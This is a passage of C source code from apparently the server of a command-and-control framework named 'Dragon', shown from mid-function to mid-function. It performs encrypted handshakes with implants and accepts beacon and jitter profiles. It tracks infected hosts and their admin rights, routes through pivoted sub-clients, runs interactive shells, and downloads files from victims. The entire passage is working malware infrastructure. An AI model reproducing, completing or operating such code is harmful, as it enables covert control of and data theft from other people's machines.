    pthread_mutex_lock(&list_mutex);
    ListeningSocket *curr = head_listeners;
    while (curr) {
        if (curr->port == port && curr->occupied
            && curr->client != NULL) {
            PACKET_DRAGON req = {0};
            strcpy(req.opCode, "0x0E");
            req.target_level = level;
            strncpy(req.target_id, client_id, ID_LEN - 1);
            if (level > 1) {
                CLIENT *dst = return_client_by_id(client_id);
                if (!dst) {
                    cmd_printf("route unknown\n");
                    pthread_mutex_unlock(&list_mutex);
                    return;
                }
                uint16_t blob_len = 0;
                if (dragon_encryption_blob(dst->key_tx, dst->iv_tx,
                                            &dst->tx_ctr,
                                            (uint8_t*)req.payload, 0,
                                            (uint8_t*)&req.payload,
                                            &blob_len) != 0) {
                    cmd_printf("[ERROR] Payload encryption failed\n");
                    pthread_mutex_unlock(&list_mutex);
                    return;
                }
                req.payload_size = blob_len;
            }
            if (send_packet(curr->client->conn, curr->client->trans, curr->client->key_tx, curr->client->iv_tx, &curr->client->tx_ctr, curr->client->ck_tx, &curr->client->tx_epoch, &req) == 0) {
                create_pending_query(client_id, REQ_LISTENERS);
                cmd_printf("Listeners list requested\n");
            } else {
                cmd_printf("Error sending listener request\n");
            }
            break;
        }
        curr = curr->next;
    }
    pthread_mutex_unlock(&list_mutex);
}

/* =========================================================================
 * send_req_routes
 *
 * Sends 0x0F to a client asking for its routing table. Same mechanism
 * as send_req_listeners.
 * ====================================================================== */
static void send_req_routes(int port, int level,
                             const char *client_id) {
    pthread_mutex_lock(&list_mutex);
    ListeningSocket *curr = head_listeners;
    while (curr) {
        if (curr->port == port && curr->occupied
            && curr->client != NULL) {
            PACKET_DRAGON req = {0};
            strcpy(req.opCode, "0x0F");
            req.target_level = level;
            strncpy(req.target_id, client_id, ID_LEN - 1);
            if (level > 1) {
                CLIENT *dst = return_client_by_id(client_id);
                if (!dst) {
                    cmd_printf("route unknown\n");
                    pthread_mutex_unlock(&list_mutex);
                    return;
                }
                uint16_t blob_len;
                if (dragon_encryption_blob(dst->key_tx, dst->iv_tx,
                                            &dst->tx_ctr,
                                            (uint8_t*)req.payload,
                                            req.payload_size,
                                            (uint8_t*)req.payload,
                                            &blob_len) != 0) {
                    cmd_printf("payload encryption failed\n");
                }
                req.payload_size = blob_len;
            }
            if (send_packet(curr->client->conn, curr->client->trans,
                             curr->client->key_tx, curr->client->iv_tx, &curr->client->tx_ctr, curr->client->ck_tx,
                             &curr->client->tx_epoch, &req) == 0) {
                create_pending_query(client_id, REQ_ROUTES);
                cmd_printf("Routes list requested\n");
            } else {
                cmd_printf("Error sending routes request\n");
            }
            break;
        }
        curr = curr->next;
    }
    pthread_mutex_unlock(&list_mutex);
}

/* =========================================================================
 * shell_q_init / shell_q_push / shell_q_pop
 *
 * Thread-safe queue for shell packets. handle_connection pushes,
 * interactive_shell pops. Pop blocks with timeout.
 * ====================================================================== */
void shell_q_init(ShellQueue *q) {
    memset(q, 0, sizeof(*q));
    pthread_mutex_init(&q->mu, NULL);
    pthread_cond_init(&q->not_empty, NULL);
}

void shell_q_push(ShellQueue *q, const PACKET_DRAGON *pkt) {
    pthread_mutex_lock(&q->mu);
    if (q->count < SHELL_QUEUE_SIZE) {
        memcpy(&q->pkts[q->tail], pkt, sizeof(*pkt));
        q->tail = (q->tail + 1) % SHELL_QUEUE_SIZE;
        q->count++;
        pthread_cond_signal(&q->not_empty);
    }
    pthread_mutex_unlock(&q->mu);
}

/* Return 0 = ok, -1 = timeout */
int shell_q_pop(ShellQueue *q, PACKET_DRAGON *pkt, int timeout_ms) {
    pthread_mutex_lock(&q->mu);
    if (q->count == 0) {
        struct timespec ts;
        clock_gettime(CLOCK_REALTIME, &ts);
        ts.tv_sec  += timeout_ms / 1000;
        ts.tv_nsec += (timeout_ms % 1000) * 1000000L;
        if (ts.tv_nsec >= 1000000000L) {
            ts.tv_sec++;
            ts.tv_nsec -= 1000000000L;
        }
        while (q->count == 0) {
            if (pthread_cond_timedwait(&q->not_empty, &q->mu, &ts)
                == ETIMEDOUT) {
                pthread_mutex_unlock(&q->mu);
                return -1;
            }
        }
    }
    memcpy(pkt, &q->pkts[q->head], sizeof(*pkt));
    q->head = (q->head + 1) % SHELL_QUEUE_SIZE;
    q->count--;
    pthread_mutex_unlock(&q->mu);
    return 0;
}

static void free_remote_listeners(RemoteListener *head)
{
    while (head) {
        RemoteListener *next = head->next;
        free(head);
        head = next;
    }
}

/* =========================================================================
 * handle_connection
 *
 * Main thread for each connected client. Does:
 * 1. X25519 handshake -> derives session keys
 * 2. Receives 0x00 init -> generates client ID
 * 3. Main loop handles all opcodes:
 *    - 0x00: new sub-client registration
 *    - 0x10: sub-client key exchange
 *    - 0x13: sub-client handshake done -> sends 0x12 with ID
 *    - 0x02: command output (prints to console)
 *    - 0x05: shell data (pushed to shell queue)
 *    - 0x0E/0x0F: listener/route responses
 *    - 0x15/0x16: file download chunks -> writes to local file
 *    - 0x1A: file upload ACK
 * Sub-client packets have double encryption - inner layer decrypted
 * by decrypt_inner_payload_if_needed.
 * ====================================================================== */
void *handle_connection(void *args) {
    ConnectionData *connData = (ConnectionData *)args;
    CLIENT *client = connData->client;
    struct ListeningSocket *ls = connData->listener;

    uint8_t ke[KEY_LEN], bi[NONCE_LEN], ck[KEY_LEN];
    if (dragon_handshake_server(client->conn, client->trans,
                                     server_priv, ke, bi, ck) != 0) {
        printf("[CRYPTO] handshake failed\n");
        if (client->conn) client->trans->close(client->conn);
        client->conn = NULL;
        if (ls->client == client || ls->client == NULL) ls->occupied = 0;
        free(connData);
        return NULL;
    }
    if (strcmp(client->trans->name, "http") == 0 ||
        strcmp(client->trans->name, "https") == 0) {
        uint8_t srv_pub[32];
        crypto_scalarmult_base(srv_pub, server_priv);
        if (!send_all(client->conn, client->trans, srv_pub, 32)) {
            printf("[CRYPTO] failed to send hs response for HTTP\n");
            if (client->conn) client->trans->close(client->conn);
            client->conn = NULL;
            if (ls->client == client || ls->client == NULL) ls->occupied = 0;
            free(connData);
            return NULL;
        }
    }
    dragon_derive_keys(ke, bi, ck, 1, client->key_tx, client->iv_tx, client->ck_tx, client->key_rx, client->iv_rx, client->ck_rx);
    sodium_memzero(ke, KEY_LEN);
    sodium_memzero(bi, NONCE_LEN);
    sodium_memzero(ck, KEY_LEN);
    client->tx_ctr       = 0;
    client->tx_epoch     = 0;
    client->rx_epoch     = 0;
    client->last_rx_ctr  = UINT64_MAX;
    free(connData);

    /* -- Receive malleable profile (opcode 0x50) -- first encrypted frame -- */
    PACKET_DRAGON prof_pkt;
    if (receive_packet(client->conn, client->trans,
                       client->key_rx, client->iv_rx, client->ck_rx, &client->rx_epoch,
                       &client->last_rx_ctr, &prof_pkt) == 0
        && strncmp(prof_pkt.opCode, OPCODE_PROFILE, 6) == 0)
    {
        if (profile_deserialize((uint8_t *)prof_pkt.payload, prof_pkt.payload_size, &client->profile) == 0) {
            client->profile_received = 1;
            client->beacon_timeout = client->profile.beacon_interval_s * (2 + client->level * 2);
            if (client->beacon_timeout < 60) client->beacon_timeout = 60;
            printf("[PROFILE] Received profile from client (beacon=%us jitter=%u%%)\n",
                   client->profile.beacon_interval_s, client->profile.jitter_pct);
            profile_dump(&client->profile);
        } else {
            fprintf(stderr, "[PROFILE] Failed to deserialize profile\n");
        }
    } else {
        fprintf(stderr, "[PROFILE] Expected 0x50 profile\n");
    }
 
    PACKET_DRAGON packet;
    if (receive_packet(client->conn, client->trans,
                        client->key_rx, client->iv_rx, client->ck_rx, &client->rx_epoch,
                        &client->last_rx_ctr, &packet) == 0)
    {
        char mac_address[18] = {0};
        char father_id[ID_LEN] = {0};
        char father_listener_name[32] = {0};
        int  init_admin = 0;
        char *token = strtok(packet.payload, "|");
        if (token) strncpy(mac_address, token, sizeof(mac_address)-1);
        token = strtok(NULL, "|");
        if (token) strncpy(father_id, token, sizeof(father_id)-1);
        token = strtok(NULL, "|");
        if (token) strncpy(father_listener_name, token, sizeof(father_listener_name)-1);
        /* admin flag (4th field for level 2+, 3rd for level 1) */
        token = strtok(NULL, "|");
        if (token) {
            init_admin = atoi(token);
        } else if (packet.target_level <= 1 && father_listener_name[0] != '\0') {
            /* level 1: strtok collapsed "||" so field 3 is admin */
            init_admin = atoi(father_listener_name);
            father_listener_name[0] = '\0';
        }

        char client_id[ID_LEN];
        int  level = packet.target_level;
        generate_sha1_id(mac_address, client_id);
        printf("Generated Client ID: %s\n", client_id);

        client->id = strdup(client_id);
        client->is_admin = init_admin;
 
        memset(&packet, 0, sizeof(packet));
        strcpy(packet.opCode, "0x00");
        packet.payload_size = 0;
        packet.target_level = level;
        strncpy(packet.target_id, client_id, ID_LEN - 1);
 
        if (send_packet(client->conn, client->trans,
                             client->key_tx, client->iv_tx, &client->tx_ctr, client->ck_tx,
                             &client->tx_epoch, &packet) != 0) {
            perror("send id init");
        }
    } else {
        printf("Failed to receive init packet\n");
        if (client->conn) client->trans->close(client->conn);
        client->conn = NULL;
        pthread_mutex_lock(&clients_collection_mutex);
        for (int ci = 0; ci < MAX_CLIENTS; ci++) {
            if (clients[ci] == client) { clients[ci] = NULL; break; }
        }
        pthread_mutex_unlock(&clients_collection_mutex);
        free(client);
        if (ls->client == client || ls->client == NULL) {
            ls->client = NULL;
            ls->occupied = 0;
        }
        return NULL;
    }

    const bson_t *document = get_client_by_id(client->id);
    if (document) {
        get_client_from_document(document, client);
        /* Client just (re)connected — force active regardless of DB state */
        client->status = "active";
        client->last_beacon = time(NULL);
        printf("[RECONNECT] Client %s reconnected (level %d)\n",
               client->id, client->level);
    } else {
        printf("Inserting to DB\n");
        insert_into_db(client);
        printf("\nDragon: ");
        fflush(stdout);
    }
 
    int in_resp_stream = 0;
    int decrypt_fail_streak = 0;
    #define MAX_DECRYPT_FAILS 5

    /* buffer to accumulate 0x02 response chunks for event push */
    char  *resp_buf = NULL;
    size_t resp_used = 0;
    size_t resp_cap  = 0;
    /* track the real source client id across 0x02 chunks (sub-client aware) */
    char   resp_target_id[ID_LEN] = {0};
    /* safety flush: timestamp of first unflushed chunk */
    time_t resp_first_chunk_time = 0;
    #define RESP_FLUSH_TIMEOUT 5  /* seconds */

    while (1) {
        /* safety flush: if response buffer has been sitting for too long
           without a terminator (e.g., terminator was lost), flush it now */
        if (resp_used > 0 && resp_first_chunk_time > 0) {
            time_t now = time(NULL);
            if (now - resp_first_chunk_time >= RESP_FLUSH_TIMEOUT) {
                fprintf(stderr, "[SAFETY-FLUSH] flushing %zu bytes for %s after %lds\n",
                        resp_used, resp_target_id, (long)(now - resp_first_chunk_time));
                resp_buf[resp_used] = '\0';
                char *src_id = (resp_target_id[0] != '\0')
                               ? resp_target_id
                               : (client->id ? client->id : "unknown");
                size_t ev_len = 16 + ID_LEN + resp_used + 2;
                char *ev = malloc(ev_len);
                if (ev) {
                    snprintf(ev, ev_len, "command_output:%s:%s",
                             src_id, resp_buf);
                    ctrl_push_event(ev);
                    free(ev);
                }
                resp_used = 0;
                resp_target_id[0] = '\0';
                resp_first_chunk_time = 0;
                in_resp_stream = 0;
            }
        }

        PACKET_DRAGON pack;
        uint8_t _wire[WIRE_FRAME_SIZE];
        size_t received = 0;
        while (received < WIRE_FRAME_SIZE) {
            int n = client->trans->recv(client->conn, _wire + received, WIRE_FRAME_SIZE - received);
            if (n <= 0) {
                if (client->in_shell) goto next_iter;
                goto disconnected;
            }
            received += (size_t)n;
        }

        uint64_t wire_ctr;
        memcpy(&wire_ctr, _wire, CTR_HDR);
        if (client->last_rx_ctr != UINT64_MAX && wire_ctr <= client->last_rx_ctr) {
            fprintf(stderr, "[REPLAY] ctr %lu <= %lu\n",
                    (unsigned long)wire_ctr, (unsigned long)client->last_rx_ctr);
            if (client->in_shell) continue;
            break;
        }

        pthread_mutex_lock(&client->crypto_mu);
        uint8_t _plain[PLAINTEXT_SIZE];
        int dec_ok = dragon_decrypt_frame(client->key_rx, client->iv_rx, _wire, _plain, NULL);
        if (dec_ok != 0) {
            pthread_mutex_unlock(&client->crypto_mu);
            decrypt_fail_streak++;
            fprintf(stderr, "[handle_connection] decrypt failed (streak %d/%d, wire_ctr=%lu)\n",
                    decrypt_fail_streak, MAX_DECRYPT_FAILS,
                    (unsigned long)wire_ctr);
            if (client->in_shell) continue;
            if (decrypt_fail_streak >= MAX_DECRYPT_FAILS) {
                fprintf(stderr, "[handle_connection] too many consecutive decrypt "
                        "failures, stream likely corrupted - disconnecting\n");
                break;
            }
            continue; /* skip this frame, try the next one */
        }
        decrypt_fail_streak = 0; /* reset on success */
        client->last_rx_ctr = wire_ctr;
        uint64_t new_ep = wire_ctr / REKEY_INTERVAL;
        while (client->rx_epoch < new_ep) {
            dragon_rekey(client->key_rx, client->ck_rx);
            client->rx_epoch++;
        }
        pthread_mutex_unlock(&client->crypto_mu);
        
        client->last_beacon = time(NULL);
        if (deserialize_packet(&pack, (char*)_plain) != 0) {
            if (client->in_shell) continue;
            break;
        }
 
        if (client->in_shell) {
            shell_q_push(&client->shell_q, &pack);
            continue;
        }
 
        /* -- sub-client init (0x00) -- */
        if (pack.target_level > 1 && !strcmp(pack.opCode, "0x00")) {
            printf("New sub client arrived\n");
            CLIENT *new_client = malloc(sizeof(CLIENT));
            if (!new_client) { perror("malloc"); continue; }
            memset(new_client, 0, sizeof(CLIENT));
            pthread_mutex_init(&new_client->crypto_mu, NULL);
            pthread_mutex_init(&new_client->shell_pkt_mu, NULL);
            pthread_cond_init(&new_client->shell_pkt_cond, NULL);
            shell_q_init(&new_client->shell_q);
            new_client->shell_pkt_ready = 0;
 
            char mac_address_sub[18] = {0};
            char father_id[ID_LEN]   = {0};
            char father_listener_name[32] = {0};
            int  sub_admin = 0;
            char *token = strtok(pack.payload, "|");
            if (token) strncpy(mac_address_sub, token, sizeof(mac_address_sub)-1);
            token = strtok(NULL, "|");
            if (token) strncpy(father_id, token, sizeof(father_id)-1);
            token = strtok(NULL, "|");
            if (token) strncpy(father_listener_name, token, sizeof(father_listener_name)-1);
            /* admin flag (4th field) */
            token = strtok(NULL, "|");
            if (token) sub_admin = atoi(token);

            char client_id_sub[ID_LEN];
            generate_sha1_id(mac_address_sub, client_id_sub);
 
            new_client->conn  = client->conn;
            new_client->trans = client->trans;
            new_client->level = pack.target_level;
            strncpy(new_client->father, father_id, ID_LEN - 1);
            new_client->father[ID_LEN-1] = '\0';
            new_client->child[0] = '\0';
            new_client->status = "active";
            new_client->test   = "NEW";
            new_client->last_beacon = time(NULL);
            new_client->id = malloc(ID_LEN);
            if (!new_client->id) {
                perror("malloc id"); free(new_client); continue;
            }
            strncpy(new_client->id, client_id_sub, ID_LEN - 1);
            new_client->id[ID_LEN-1] = '\0';
            strncpy(new_client->listener_name, client->listener_name, sizeof(new_client->listener_name) - 1);
            new_client->listener_name[sizeof(new_client->listener_name) - 1] = '\0';
            new_client->listener_port = client->listener_port;
            new_client->address = client->address;
            new_client->is_admin = sub_admin;
            /* resolve real transport from father listener name */
            if (!registry_get_transport(father_listener_name,
                    new_client->real_transport, sizeof(new_client->real_transport))) {
                /* fallback: use relay transport */
                snprintf(new_client->real_transport, sizeof(new_client->real_transport),
                         "%s", client->trans ? client->trans->name : "N/A");
            }
            add_client(new_client);
 
            notify_parents_of_new_client(client,
                                          client_id_sub,
                                          pack.target_level,
                                          father_listener_name, father_id);
        }
 
        /* -- handshake sub-client (0x10) -- */
        else if (!strcmp(pack.opCode, "0x10")) {
            printf("[HANDSHAKE] 0x10 from sub-client\n");
            if (pack.payload_size != 32) {
                printf("[ERROR] Invalid pubkey size\n"); continue;
            }
            uint8_t pub_subclient[32];
            memcpy(pub_subclient, pack.payload, 32);
 
            uint8_t shared[32];
            if (crypto_scalarmult(shared, server_priv, pub_subclient) != 0) {
                printf("[CRYPTO] scalarmult failed\n"); continue;
            }
            uint8_t km[64];
            crypto_kdf_derive_from_key(km, 64, 0x01, "DRAGONHS", shared);
            uint8_t ke_sub[KEY_LEN], bi_sub[NONCE_LEN], ck_sub[KEY_LEN];
            crypto_generichash(ke_sub, KEY_LEN,   km, 64, (uint8_t*)"enc", 3);
            crypto_generichash(bi_sub, NONCE_LEN, km, 64, (uint8_t*)"iv",  2);
            crypto_generichash(ck_sub, KEY_LEN,   km, 64, (uint8_t*)"ck",  2);
            sodium_memzero(shared, sizeof shared);
            sodium_memzero(km,     sizeof km);
 
            CLIENT *sub = return_client_by_id(pack.target_id);
            if (!sub) {
                printf("[ERROR] Sub-client %s not found\n", pack.target_id);
                continue;
            }
            dragon_derive_keys(ke_sub, bi_sub, ck_sub, 1, sub->key_tx, sub->iv_tx, sub->ck_tx, sub->key_rx, sub->iv_rx, sub->ck_rx);
            sodium_memzero(ke_sub, KEY_LEN);
            sodium_memzero(bi_sub, NONCE_LEN);
            sodium_memzero(ck_sub, KEY_LEN);
            sub->tx_ctr      = 0;
            sub->tx_epoch    = 0;
            sub->rx_epoch    = 0;
            sub->last_rx_ctr = UINT64_MAX;
            sub->status = "active";
            sub->last_beacon = time(NULL);
 
            /* Invia 0x11 - ACK */
            PACKET_DRAGON ack = {0};
            strcpy(ack.opCode, "0x11");
            ack.target_level = sub->level;
            strncpy(ack.target_id, sub->id, ID_LEN - 1);
            uint16_t ack_blob_len = 0;
            if (dragon_encryption_blob(sub->key_tx, sub->iv_tx,
                                        &sub->tx_ctr,
                                        (uint8_t*)ack.payload, 0,
                                        (uint8_t*)&ack.payload,
                                        &ack_blob_len) != 0) {
                printf("[ERROR] Encrypt 0x11 failed\n"); continue;
            }
            ack.payload_size = ack_blob_len;
            if (send_packet(client->conn, client->trans,
                             client->key_tx, client->iv_tx, &client->tx_ctr, client->ck_tx,
                             &client->tx_epoch, &ack) != 0) {
                printf("[ERROR] Send 0x11 failed\n"); continue;
            }
            printf("[HANDSHAKE] 0x11 inviato a %s\n", sub->id);
        }

        else if (!strcmp(pack.opCode, "0x13")) {
            printf("[HANDSHAKE] 0x13 from sub-client %s\n", pack.target_id);
 
            CLIENT *sub = return_client_by_id(pack.target_id);
            if (!sub) {
                printf("[ERROR] 0x13: sub-client %s not found\n",
                       pack.target_id);
                continue;
            }
 
            PACKET_DRAGON id_assign = {0};
            strcpy(id_assign.opCode, "0x12");
            id_assign.target_level = sub->level;
            strncpy(id_assign.target_id, sub->id, ID_LEN - 1);
            uint16_t id_blob_len = 0;
            if (dragon_encryption_blob(sub->key_tx, sub->iv_tx,
                                        &sub->tx_ctr,
                                        (uint8_t*)id_assign.payload, 0,
                                        (uint8_t*)&id_assign.payload,
                                        &id_blob_len) != 0) {
                printf("[ERROR] Encrypt 0x12 failed\n"); continue;
            }
            id_assign.payload_size = id_blob_len;
            if (send_packet(client->conn, client->trans,
                             client->key_tx, client->iv_tx, &client->tx_ctr, client->ck_tx,
                             &client->tx_epoch, &id_assign) != 0) {
                printf("[ERROR] Send 0x12 failed\n"); continue;
            }
            printf("[HANDSHAKE] Sub-client %s ready\n", sub->id);
        }
 
        /* -- tutti gli altri opcode -- */
        else {
            if (!strcmp(pack.opCode, "0x01")) {
                if (decrypt_inner_payload_if_needed(&pack) != 0) {
                    continue;
                }
                if (pack.target_level > 1) {
                    CLIENT *sub = return_client_by_id(pack.target_id);
                    if (sub) sub->last_beacon = time(NULL);
                }
            } else if (!strcmp(pack.opCode, "0x02")) {
                if (pack.target_level > 1) {
                    fprintf(stderr, "[DBG-0x02] sub %s raw_sz=%u ",
                            pack.target_id, pack.payload_size);
                }
                if (decrypt_inner_payload_if_needed(&pack) != 0) {
                    if (pack.target_level > 1) {
                        fprintf(stderr, "-> INNER DECRYPT FAILED\n");
                        /* If we have buffered output for this sub-client,
                         * flush it now — the terminator may be lost because
                         * the client was marked dead (return_client_by_id
                         * returned NULL) or keys desynced. */
                        if (resp_used > 0 && resp_target_id[0] != '\0'
                            && strcmp(resp_target_id, pack.target_id) == 0) {
                            fprintf(stderr, "[SAFETY-FLUSH] decrypt fail for %s, flushing %zu bytes\n",
                                    pack.target_id, resp_used);
                            resp_buf[resp_used] = '\0';
                            size_t fl = 16 + ID_LEN + resp_used + 2;
                            char *fev = malloc(fl);
                            if (fev) {
                                snprintf(fev, fl, "command_output:%s:%s",
                                         resp_target_id, resp_buf);
                                ctrl_push_event(fev);
                                free(fev);
                            }
                            resp_used = 0;
                            resp_target_id[0] = '\0';
                            resp_first_chunk_time = 0;
                            in_resp_stream = 0;
                        }
                    }
                    continue;
                }
                if (pack.target_level > 1) {
                    fprintf(stderr, "-> clear_sz=%u%s\n",
                            pack.payload_size,
                            pack.payload_size == 0 ? " [TERMINATOR]" : "");
                }
                if (pack.payload_size == 0) {
                    /* empty 0x02 = end-of-response terminator */
                    if (!in_resp_stream) {
                        printf("\n[RESP %s:%d]\n",
                               inet_ntoa(client->address.sin_addr),
                               ntohs(client->address.sin_port));
                    }
                    putchar('\n');
                    fflush(stdout);
                    in_resp_stream = 0;

                    /* push accumulated response as event */
                    if (resp_buf && resp_used > 0) {
                        resp_buf[resp_used] = '\0';
                        /* use the real source id: for sub-clients it was
                           saved from the data chunks, for direct clients
                           fall back to the connection's own id */
                        char *src_id = (resp_target_id[0] != '\0')
                                       ? resp_target_id
                                       : (client->id ? client->id : "unknown");
                        size_t ev_len = 16 + ID_LEN + resp_used + 2;
                        char *ev = malloc(ev_len);
                        if (ev) {
                            snprintf(ev, ev_len, "command_output:%s:%s",
                                     src_id, resp_buf);
                            ctrl_push_event(ev);
                            free(ev);
                        }
                    }
                    /* reset accumulation buffer and target tracker */
                    resp_used = 0;
                    resp_target_id[0] = '\0';
                    resp_first_chunk_time = 0;
                } else {
                    /* determine the real source of this chunk */
                    const char *chunk_src = (pack.target_level > 1 && pack.target_id[0] != '\0')
                                            ? pack.target_id
                                            : (client->id ? client->id : "");

                    /* if the source changed mid-stream, flush the previous
                       response so outputs from different clients don't mix */
                    if (resp_used > 0 && resp_target_id[0] != '\0'
                        && strcmp(resp_target_id, chunk_src) != 0) {
                        resp_buf[resp_used] = '\0';
                        size_t fl = 16 + ID_LEN + resp_used + 2;
                        char *fev = malloc(fl);
                        if (fev) {
                            snprintf(fev, fl, "command_output:%s:%s",
                                     resp_target_id, resp_buf);
                            ctrl_push_event(fev);
                            free(fev);
                        }
                        resp_used = 0;
                        resp_target_id[0] = '\0';
                        resp_first_chunk_time = 0;
                        in_resp_stream = 0;
                    }

                    if (!in_resp_stream) {
                        printf("\n[RESP %s:%d]\n",
                               inet_ntoa(client->address.sin_addr),
                               ntohs(client->address.sin_port));
                        in_resp_stream = 1;
                    }
                    write(STDOUT_FILENO, pack.payload, pack.payload_size);
                    fflush(stdout);

                    /* remember the real source client id for the event */
                    strncpy(resp_target_id, chunk_src, ID_LEN - 1);
                    resp_target_id[ID_LEN - 1] = '\0';

                    /* accumulate chunk into resp_buf */
                    size_t need = resp_used + pack.payload_size;
                    if (need + 1 > resp_cap) {
                        size_t newcap = resp_cap ? resp_cap * 2 : 4096;
                        while (newcap < need + 1) newcap *= 2;
                        char *tmp = realloc(resp_buf, newcap);
                        if (tmp) {
                            resp_buf = tmp;
                            resp_cap = newcap;
                        }
                    }
                    if (resp_buf && resp_used + pack.payload_size < resp_cap) {
                        memcpy(resp_buf + resp_used, pack.payload, pack.payload_size);
                        resp_used += pack.payload_size;
                        if (resp_first_chunk_time == 0)
                            resp_first_chunk_time = time(NULL);
                    }
                }
            } else if (!strcmp(pack.opCode, "0x0E")) {
                if (decrypt_inner_payload_if_needed(&pack) != 0)
                    continue;
                PendingQuery *pq = find_pending_query(pack.target_id,
                                                       REQ_LISTENERS);
                if (pq) {
                    if (pack.payload_size == 0 ||
                        (pack.target_level > 1 &&
                         pack.payload_size == TAG_LEN))
                    {
                        pq->buffer[pq->used] = '\0';
                        printf("\n[Listeners of %s]\n%s\n",
                               pack.target_id, pq->buffer);

                        /* push event with listeners data */
                        {
                            size_t ev_len = 32 + ID_LEN + pq->used;
                            char *ev = malloc(ev_len);
                            if (ev) {
                                snprintf(ev, ev_len, "client_listeners:%s:%s",
                                         pack.target_id, pq->buffer);
                                ctrl_push_event(ev);
                                free(ev);
                            }
                        }

                        remove_pending_query(pq);
                        printf("\nDragon: ");
                        continue;
                    }
                    size_t need = pq->used + pack.payload_size;
                    if (need + 1 > pq->cap) {
                        size_t newcap = pq->cap * 2;
                        while (newcap < need + 1) newcap *= 2;
                        char *tmp = realloc(pq->buffer, newcap);
                        if (!tmp) { remove_pending_query(pq); continue; }
                        pq->buffer = tmp;
                        pq->cap    = newcap;
                    }
                    memcpy(pq->buffer + pq->used, pack.payload, pack.payload_size);
                    pq->used += pack.payload_size;
                }
                continue;
 
            } else if (!strcmp(pack.opCode, "0x0F")) {
                if (decrypt_inner_payload_if_needed(&pack) != 0)
                    continue;
                PendingQuery *pq = find_pending_query(pack.target_id,
                                                       REQ_ROUTES);
                if (pq) {
                    if (pack.payload_size == 0 ||
                        (pack.target_level > 1 &&
                         pack.payload_size == TAG_LEN))
                    {
                        pq->buffer[pq->used] = '\0';
                        printf("\n[Routes of %s]\n%s\n",
                               pack.target_id, pq->buffer);

                        /* push event with routes data */
                        {
                            size_t ev_len = 32 + ID_LEN + pq->used;
                            char *ev = malloc(ev_len);
                            if (ev) {
                                snprintf(ev, ev_len, "client_routes:%s:%s",
                                         pack.target_id, pq->buffer);
                                ctrl_push_event(ev);
                                free(ev);
                            }
                        }

                        remove_pending_query(pq);
                        printf("\nDragon: ");
                        continue;
                    }
                    size_t need = pq->used + pack.payload_size;
                    if (need + 1 > pq->cap) {
                        size_t newcap = pq->cap * 2;
                        while (newcap < need + 1) newcap *= 2;
                        char *tmp = realloc(pq->buffer, newcap);
                        if (!tmp) { remove_pending_query(pq); continue; }
                        pq->buffer = tmp;
                        pq->cap    = newcap;
                    }
                    memcpy(pq->buffer + pq->used, pack.payload, pack.payload_size);
                    pq->used += pack.payload_size;
                }
                continue;
            } else if (!strcmp(pack.opCode, "0x1E")) {
                /* Listener ACK from client */
                if (decrypt_inner_payload_if_needed(&pack) != 0)
                    continue;
                char ack_buf[128];
                size_t alen = pack.payload_size < sizeof(ack_buf) - 1
                            ? pack.payload_size : sizeof(ack_buf) - 1;
                memcpy(ack_buf, pack.payload, alen);
                ack_buf[alen] = '\0';

                char *a_name  = strtok(ack_buf, "|");
                char *a_port  = strtok(NULL, "|");
                char *a_trans = strtok(NULL, "|");
                char *a_stat  = strtok(NULL, "|");
                if (!a_name || !a_port || !a_trans || !a_stat) continue;

                /* identify target client */
                CLIENT *target = client;              /* default: level 1 */
                if (pack.target_level > 1) {
                    target = return_client_by_id(pack.target_id);
                    if (!target) continue;
                }

                if (strcmp(a_stat, "ok") == 0) {
                    RemoteListener *rl = calloc(1, sizeof(RemoteListener));
                    strncpy(rl->name, a_name, sizeof(rl->name) - 1);
                    rl->port = atoi(a_port);
                    strncpy(rl->transport, a_trans, sizeof(rl->transport) - 1);
                    rl->profile = g_profile;
                    rl->next = target->remote_listeners;
                    target->remote_listeners = rl;
                    int cid = -1;
                    for (int i = 0; i < MAX_CLIENTS; i++) {
                        if (clients[i] == target) { cid = i; break; }
                    }
                    registry_add_listener(a_name, atoi(a_port), a_trans, cid,
                                          target->id, &g_profile);
                    printf("\n[ACK] Listener '%s' started on %s (port %s, %s)\n",
                           a_name, pack.target_id, a_port, a_trans);

                    {
                        char ev[256];
                        snprintf(ev, sizeof(ev),
                                 "listener_ack:%s:ok:%s:%s:%s",
                                 pack.target_id, a_name, a_port, a_trans);
                        ctrl_push_event(ev);
                    }

                    printf("Dragon: ");
                    fflush(stdout);
                } else {
                    printf("\n[ACK] Listener '%s' FAILED on %s (port %s, %s)\n",
                           a_name, pack.target_id, a_port, a_trans);

                    {
                        char ev[256];
                        snprintf(ev, sizeof(ev),
                                 "listener_ack:%s:fail:%s:%s:%s",
                                 pack.target_id, a_name, a_port, a_trans);
                        ctrl_push_event(ev);
                    }

                    printf("Dragon: ");
                    fflush(stdout);
                }
                continue;
            } else if (!strcmp(pack.opCode, "0x1A")) {
                if (decrypt_inner_payload_if_needed(&pack) != 0) continue;
                uint8_t status = (pack.payload_size >= 1)
                                ? (uint8_t)pack.payload[0] : 0;
                if (status == 0) {
                    printf("[UPLOAD] Client has received correctly\n");
                    char ev[128];
                    snprintf(ev, sizeof(ev), "upload_ack:%s:ok",
                             client->id ? client->id : "unknown");
                    ctrl_push_event(ev);
                } else {
                    printf("[UPLOAD] Error client side(status=%d)\n", status);
                    char ev[128];
                    snprintf(ev, sizeof(ev), "upload_ack:%s:fail:%d",
                             client->id ? client->id : "unknown", status);
                    ctrl_push_event(ev);
                }
                printf("\nDragon: "); fflush(stdout);
            } else if (!strcmp(pack.opCode, "0x15")) {
                if (decrypt_inner_payload_if_needed(&pack) != 0) continue;

                CLIENT *xfer_client;
                if (pack.target_level > 1) {
                    xfer_client = return_client_by_id(pack.target_id);
                    if (!xfer_client) continue;
                } else {
                    xfer_client = client;
                }

                if (!xfer_client->xfer_dl_active || !xfer_client->xfer_dl_fp) continue;
                if (pack.payload_size < 4) continue;

                size_t data_len = pack.payload_size - 4;
                if (data_len > 0) {
                    fwrite(pack.payload + 4, 1, data_len, xfer_client->xfer_dl_fp);
                    xfer_client->xfer_dl_bytes += data_len;
                }

            } else if (!strcmp(pack.opCode, "0x16")) {
                if (decrypt_inner_payload_if_needed(&pack) != 0) continue;

                CLIENT *xfer_client;
                if (pack.target_level > 1) {
                    xfer_client = return_client_by_id(pack.target_id);
                    if (!xfer_client) continue;
                } else {
                    xfer_client = client;
                }

                if (!xfer_client->xfer_dl_active || !xfer_client->xfer_dl_fp) continue;

                fflush(xfer_client->xfer_dl_fp);
                fclose(xfer_client->xfer_dl_fp);
                xfer_client->xfer_dl_fp = NULL;
                xfer_client->xfer_dl_active = 0;
